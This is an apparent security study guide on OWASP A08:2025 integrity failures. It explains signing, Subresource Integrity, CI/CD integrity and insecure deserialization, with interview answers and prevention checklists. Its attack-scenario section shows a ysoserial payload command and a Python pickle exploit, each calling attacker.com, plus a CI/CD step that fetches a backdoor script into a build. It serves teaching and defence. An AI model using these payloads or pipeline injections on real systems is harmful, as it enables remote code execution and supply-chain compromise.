# 🛡️ A08:2025 — Software or Data Integrity Failures

> **OWASP Top 10 Rank:** #8 (Unchanged from 2021; slight name clarification)
> **Key CWEs:** CWE-829 (Untrusted Control Sphere), CWE-915 (Mass Assignment), CWE-502 (Insecure Deserialization)

---

## 📋 Table of Contents

1. [What Are Integrity Failures?](#-what-are-integrity-failures)
2. [Why It Matters](#-why-it-matters)
3. [Core Concepts Explained](#-core-concepts-explained)
4. [Common Vulnerability Types](#-common-vulnerability-types)
5. [Practical Attack Scenarios](#-practical-attack-scenarios)
6. [How to Detect (VAPT Approach)](#-how-to-detect-vapt-approach)
7. [How to Prevent](#-how-to-prevent)
8. [Interview Q&A](#-interview-qa)
9. [Tools & Resources](#-tools--resources)
10. [Quick Reference Cheat Sheet](#-quick-reference-cheat-sheet)

---

## 🧠 What Are Integrity Failures?

**Software or Data Integrity Failures** occur when code or data is accepted and used WITHOUT verifying that it hasn't been tampered with. This includes insecure CI/CD pipelines, unsigned software updates, insecure deserialization, and trusting content from untrusted sources.

### Simple Analogy

Imagine receiving a package in the mail. You should check:

- Is the **seal intact**? (Integrity verification)
- Is it from the **expected sender**? (Source verification)
- Has anyone **opened and resealed** it? (Tampering detection)

If you just open and use whatever arrives without checking, someone could send you a tampered package with harmful contents.

```
┌─────────────────────────────────────────────────────────────────┐
│              INTEGRITY FAILURES                                 │
│                                                                 │
│  Code / Data / Updates                                          │
│       │                                                         │
│       ▼                                                         │
│  ┌─────────────────┐                                            │
│  │ Is it signed?   │──── No ──► ⚠️ Integrity Failure!          │
│  │ Is it verified? │                                            │
│  │ Is source       │──── No ──► ⚠️ Integrity Failure!          │
│  │   trusted?      │                                            │
│  │ Has it been     │──── Yes ─► ⚠️ Integrity Failure!          │
│  │   tampered?     │                                            │
│  └─────────────────┘                                            │
│       │                                                         │
│       ▼                                                         │
│  All verified? ──► ✅ Safe to use                               │
└─────────────────────────────────────────────────────────────────┘
```

### Relationship to A03 (Supply Chain Failures)

- **A03** = Broader supply chain management (tracking versions, scanning vulnerabilities, managing CI/CD)
- **A08** = Lower-level integrity verification (signatures, checksums, deserialization trust)

---

## 🎯 Why It Matters

| Metric         | Value                                                      |
| -------------- | ---------------------------------------------------------- |
| **OWASP Rank** | #8                                                         |
| **Impact**     | Remote Code Execution, data tampering, unauthorized access |
| **Key Risk**   | Trusting unverified code/data as legitimate                |

### Real-World Breaches

| Incident                | Root Cause                                                                   |
| ----------------------- | ---------------------------------------------------------------------------- |
| **SolarWinds (2020)**   | Build system compromised → malicious update distributed to 18K organizations |
| **Codecov (2021)**      | Bash uploader script tampered → CI/CD secrets stolen from thousands of repos |
| **ua-parser-js (2021)** | Open-source npm package hijacked → crypto miner injected                     |
| **PHP.net (2021)**      | Source code repo compromised → backdoor in PHP 8.1 development               |

---

## 📚 Core Concepts Explained

### 1. Digital Signatures & Code Signing

```
DIGITAL SIGNATURES:
─────────────────────────────────────────────────────
Creator ──[Private Key]──► Sign(code) ──► code + signature
Consumer ──[Public Key]──► Verify(code, signature) ──► ✅ or ❌

HOW IT WORKS:
1. Developer computes hash of the code/artifact
2. Developer encrypts hash with their PRIVATE key → signature
3. Consumer decrypts signature with developer's PUBLIC key
4. Consumer computes their own hash of the received code
5. If hashes match → Code is authentic and untampered ✅
6. If hashes differ → Code has been tampered with! ❌

TOOLS:
  npm: npm publish --access public (with 2FA)
  Docker: Docker Content Trust (DCT) / cosign
  Java: JAR signing (jarsigner)
  Linux: GPG signatures on packages
  General: Sigstore / cosign for supply chain
```

### 2. Insecure Deserialization

```
SERIALIZATION = Converting objects to a transportable format
DESERIALIZATION = Converting back to objects

EXAMPLE:
  Object: {name: "John", role: "user", balance: 1000}
  Serialized (JSON): '{"name":"John","role":"user","balance":1000}'
  Serialized (Java): rO0ABXNyAA5... (binary)
  Serialized (PHP): a:3:{s:4:"name";s:4:"John";...}
  Serialized (Python/Pickle): \x80\x03}q\x00...

THE DANGER:
─────────────────────────────────────────────────────
If the application deserializes data from an untrusted source
WITHOUT validation, the attacker can:

1. Modify object properties:
   Change role:"user" → role:"admin"
   Change balance:1000 → balance:999999

2. Inject malicious objects (gadget chains):
   PHP: Create objects that execute code when deserialized
   Java: Use gadget chains (ysoserial) for RCE
   Python: pickle.loads() can execute arbitrary code!

3. Achieve Remote Code Execution! 🚨
```

### 3. Subresource Integrity (SRI)

```html
<!-- ❌ UNSAFE: Loading jQuery from CDN without verification -->
<script src="https://cdn.example.com/jquery-3.7.0.min.js"></script>
<!-- If CDN is compromised, malicious JavaScript runs! -->

<!-- ✅ SAFE: Using Subresource Integrity (SRI) -->
<script
  src="https://cdn.example.com/jquery-3.7.0.min.js"
  integrity="sha384-1BmE4kWBq78iYhFldvKuhfTAU6auU8tT94WrHftjDbrCEXSU1oBoqyl2QvZ6jIW3"
  crossorigin="anonymous"
></script>
<!-- Browser verifies hash before executing the script! -->
<!-- If content has been modified → script is BLOCKED ✅ -->
```

### 4. CI/CD Pipeline Integrity

```
INSECURE CI/CD:
─────────────────────────────────────────────────────
Code Repo ──► Build Server ──► Artifact ──► Production
     ❌            ❌             ❌            ❌
  No code      No build       No signing    No verification
  signing      isolation      of artifacts   before deploy

SECURE CI/CD:
─────────────────────────────────────────────────────
Code Repo ──► Build Server ──► Artifact ──► Production
     ✅            ✅             ✅            ✅
  Signed       Isolated       Signed       Verify signature
  commits      environment    builds       before deploy
  + reviews    + no secrets   + SBOM       + staged rollout
               in logs                     + immutable infra
```

---

## 🔍 Common Vulnerability Types

### Type 1: Insecure Deserialization (Java)

```java
// ❌ VULNERABLE: Deserializing untrusted data
ObjectInputStream ois = new ObjectInputStream(
    new ByteArrayInputStream(userProvidedData)
);
Object obj = ois.readObject();  // Can execute arbitrary code!

// Attack: Attacker sends serialized Java object containing
// gadget chain (using ysoserial tool):
// java -jar ysoserial.jar CommonsCollections1 "whoami" > payload.ser
// Sends payload.ser → Server deserializes → RCE!

// ✅ SAFE: Use JSON or allowlist deserialization
// Option 1: Use JSON instead of Java serialization
ObjectMapper mapper = new ObjectMapper();
User user = mapper.readValue(jsonInput, User.class);

// Option 2: Validate class before deserialization
ObjectInputStream ois = new ValidatingObjectInputStream(input);
ois.accept(User.class);  // Only allow specific classes
```

### Type 2: Unsigned Auto-Updates

```
VULNERABLE UPDATE FLOW:
─────────────────────────────────────────────────────
1. Application checks for updates:
   GET http://updates.example.com/latest.zip (HTTP, not HTTPS!)

2. Downloads update without verification

3. Applies update — replaces application files

4. If attacker intercepts (MITM or DNS hijack):
   → Serves malicious update
   → Application auto-installs malware! 🚨

SECURE UPDATE FLOW:
─────────────────────────────────────────────────────
1. Application checks for updates:
   GET https://updates.example.com/latest.zip (HTTPS)
   GET https://updates.example.com/latest.zip.sig (signature)

2. Verifies signature using embedded public key

3. Only applies update if signature is valid

4. Even if attacker intercepts, they can't sign the update!
```

### Type 3: Untrusted Functionality Inclusion

```
SCENARIO: Cookie Sharing with Third Party
─────────────────────────────────────────────────────
Your domain: myCompany.com
Support provider: support.myCompany.com → maps to SupportProvider.com

Problem:
  Cookies set on myCompany.com are sent to ALL subdomains
  Including support.myCompany.com (which is actually SupportProvider.com)!

  Anyone at SupportProvider.com can read your users' cookies
  → Session hijacking for ALL users who visited support! 🚨

Fix:
  ✅ Set cookie domain precisely (not *.myCompany.com)
  ✅ Use separate domains for third-party services
  ✅ Implement proper trust boundary separation
```

---

## 💣 Practical Attack Scenarios

### Scenario 1: Java Deserialization RCE

```bash
# Using ysoserial to generate exploit payload
$ java -jar ysoserial.jar CommonsCollections1 "curl http://attacker.com/proof" > payload.ser

# Convert to base64 for HTTP transmission
$ base64 payload.ser > payload.b64

# Send via HTTP request
$ curl -X POST https://target.com/api/data \
  -H "Content-Type: application/x-java-serialized-object" \
  --data-binary @payload.ser

# If vulnerable → server executes "curl http://attacker.com/proof"
# Attacker sees the callback → RCE confirmed! 🚨

# DETECTION: Look for "rO0AB" (base64 of Java serialization magic bytes)
# or "0xACED0005" in hex
```

### Scenario 2: Python Pickle Deserialization

```python
# ❌ VULNERABLE: Loading pickle from untrusted source
import pickle

# Attacker creates malicious pickle:
class Exploit:
    def __reduce__(self):
        import os
        return (os.system, ('curl http://attacker.com/pwned',))

# Serialize the exploit
payload = pickle.dumps(Exploit())

# If application loads this pickle:
pickle.loads(payload)  # Executes os.system('curl ...')!

# ✅ SAFE: Use JSON or validate pickle contents
import json
data = json.loads(untrusted_input)  # Cannot execute code!
```

### Scenario 3: CI/CD Pipeline Compromise

```
ATTACK FLOW:
─────────────────────────────────────────────────────
1. Attacker compromises a developer's workstation (phishing)
2. Uses stolen credentials to access CI/CD system
3. Modifies build pipeline to inject backdoor:

   # Original pipeline step:
   - run: npm build

   # Modified by attacker:
   - run: npm build
   - run: curl http://attacker.com/backdoor.js >> dist/app.js

4. Next build produces trojaned application
5. Deployed to production → all users get backdoor 🚨

DETECTION:
  ✅ Review all CI/CD config changes (audit log)
  ✅ Require PR reviews for pipeline changes
  ✅ Compare build artifacts against expected checksums
  ✅ Monitor for unexpected outbound connections in builds
```

---

## 🔬 How to Detect (VAPT Approach)

```
□ Check for deserialization of untrusted data (Java, PHP, Python)
□ Look for "rO0AB" (Java), "O:" (PHP), pickle (Python) in requests
□ Test if application accepts and processes serialized objects
□ Check if CDN scripts use SRI (Subresource Integrity)
□ Check if software updates are signed and verified
□ Review CI/CD pipeline for integrity controls
□ Check for unsigned/unencrypted data exchange between services
□ Test for mass assignment vulnerabilities
```

---

## 🛡️ How to Prevent

```
✅ Use digital signatures to verify software/data sources
✅ Use SRI for all third-party scripts (CDN resources)
✅ Only consume libraries from trusted repositories
✅ Sign all build artifacts and verify before deployment
✅ Avoid deserializing untrusted data (use JSON instead)
✅ If deserialization needed, use strict type allow-listing
✅ Review CI/CD pipeline config changes with code review
✅ Ensure CI/CD has proper separation of duties + access control
✅ Implement integrity checks on all data exchanges
✅ Use SLSA framework for software supply chain integrity
```

---

## 💬 Interview Q&A

### Q1: What is insecure deserialization?

**A:** Insecure deserialization occurs when an application accepts serialized objects from untrusted sources and deserializes them without validation. Serialized objects can contain executable code, so an attacker can craft malicious serialized data that, when deserialized, executes arbitrary commands. This commonly leads to RCE. Prevention: use JSON instead, implement type allow-lists, and never deserialize from untrusted sources.

### Q2: What is Subresource Integrity (SRI)?

**A:** SRI is a security feature that allows browsers to verify that resources they fetch (scripts, stylesheets from CDNs) are delivered without unexpected manipulation. You provide a cryptographic hash in the `integrity` attribute. The browser computes the hash of the downloaded file and only executes it if the hashes match. If the CDN is compromised, the modified script won't match the hash and will be blocked.

### Q3: What is the difference between A03 and A08?

**A:** **A03 (Supply Chain)** covers the broader management of third-party components — tracking versions, scanning for vulnerabilities, securing CI/CD pipelines. **A08 (Integrity)** focuses on lower-level trust verification — ensuring that code, data, and updates haven't been tampered with (signatures, checksums, deserialization safety).

### Q4: How do you detect insecure deserialization in Java?

**A:** Look for Java serialization signatures: `rO0AB` in base64, `0xACED0005` in hex. Check if endpoints accept `application/x-java-serialized-object`. Use tools like ysoserial to generate test payloads. In code review, search for `ObjectInputStream.readObject()` without class validation. Use Java Deserialization Scanner (Burp extension).

### Q5: What is SLSA and how does it help?

**A:** SLSA (Supply Chain Levels for Software Artifacts) is a security framework that provides increasing levels of supply chain integrity guarantees. It covers source integrity (who wrote the code), build integrity (was the build process tampered with), and provenance (can you trace an artifact back to its source). Levels range from SLSA 1 (basic) to SLSA 4 (highest integrity).

---

## 🛠️ Tools & Resources

| Tool                             | Purpose                                       |
| -------------------------------- | --------------------------------------------- |
| **ysoserial**                    | Java deserialization exploit payloads         |
| **Java Deserialization Scanner** | Burp Suite extension for detecting Java deser |
| **cosign**                       | Sign and verify container images              |
| **Sigstore**                     | Open-source signing infrastructure            |
| **SRI Hash Generator**           | Generate SRI hashes for web resources         |

### References

- [OWASP Cheat Sheet: Deserialization](https://wiki.owasp.org/index.php/Deserialization_Cheat_Sheet)
- [OWASP Cheat Sheet: Software Supply Chain](https://cheatsheetseries.owasp.org/cheatsheets/Software_Supply_Chain_Security_Cheat_Sheet.html)
- [SLSA Framework](https://slsa.dev/)
- [Sigstore](https://www.sigstore.dev/)

---

## 📌 Quick Reference Cheat Sheet

```
┌─────────────────────────────────────────────────────────────────┐
│       SOFTWARE/DATA INTEGRITY — QUICK REFERENCE                 │
├─────────────────────────────────────────────────────────────────┤
│                                                                 │
│  ATTACK                 │  DEFENSE                              │
│  ─────────────────────  │  ──────────────────────────────────── │
│  Insecure deserialization│  Use JSON; type allow-listing        │
│  Unsigned updates        │  Code signing + signature verify     │
│  CDN tampering           │  Subresource Integrity (SRI)         │
│  CI/CD compromise        │  Review pipelines, sign builds       │
│  Untrusted inclusions    │  Trust boundaries, cookie scoping    │
│  Mass assignment         │  Explicit attribute allow-listing    │
│                                                                 │
│  DETECTION SIGNATURES:                                          │
│  Java:   rO0AB (base64), 0xACED0005 (hex)                     │
│  PHP:    O:4:"User":... or a:3:{s:...                          │
│  Python: \x80\x03 (pickle header)                              │
│                                                                 │
└─────────────────────────────────────────────────────────────────┘
```

---

> **Previous:** [← A07:2025 — Authentication Failures](./7-authentication_failures.md)
> **Next:** [A09:2025 — Security Logging & Alerting Failures →](./9-security_logging_alerting_failures.md)
